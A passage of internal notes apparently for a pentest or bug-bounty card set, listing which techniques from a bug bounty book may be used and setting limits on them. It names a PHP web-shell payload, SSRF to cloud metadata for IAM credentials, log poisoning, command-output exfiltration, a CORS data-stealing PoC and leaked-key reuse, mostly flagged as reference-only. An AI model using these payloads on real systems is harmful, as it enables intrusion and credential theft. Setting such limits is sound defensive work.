  - android-app-pentest (mobile) — exported components, content providers, pinning bypass, Frida/objection, WebView bridges; no card (skill `apk-redteam-pipeline` exists). Mobile, so optional for a web card set.
- arsenal candidates: none (all textbook summaries of Bug Bounty Bootcamp; no specific real-world bug).
- floor flags:
  - Part 13 / 15: SSRF/XXE to metadata — post says retrieve IAM credentials; floor: one index path, then ONE credential document unless the program's rules forbid it — redacted at capture, never used, validated or reused, no sweeps; using it is the described, unfired ceiling. SSRFmap `aws`/portscan modules and Gopherus gopher payloads to Redis/MySQL = state-changing on internal services → reference-only on prod.
  - Part 15: billion-laughs entity expansion = DoS → reference-only (post itself says never on prod).
  - Part 18: web-shell upload (`<?php system($_GET['c']); ?>`), weevely, LFI log poisoning (writes attacker code into server logs), LinPEAS/pspy post-exploitation, `$(id|base64)` output exfil → reference-only; benign marker / bare OOB callback instead.
  - Part 19: CORS PoC exfiltrates response to a collaborator via `new Image().src` → render-in-page only.
  - Part 21: "use the leaked secret" / `aws sts get-caller-identity` / enumerate-iam with leaked keys = credential reuse → conflicts with Floor §1.3 (secrets reported, never used); reference-only unless operator/program explicitly authorizes.
  - Part 23: Frida/objection/repackaging — own device only; fine.
  - Part 24: GraphQL nested-query DoS and login-batching brute force → DoS/brute at scale is reference-only; a tiny bounded batch on own account is the proof.
  - Part 25: fuzzing rate — operator-launched, rate-capped (`-rate`), in-scope only.
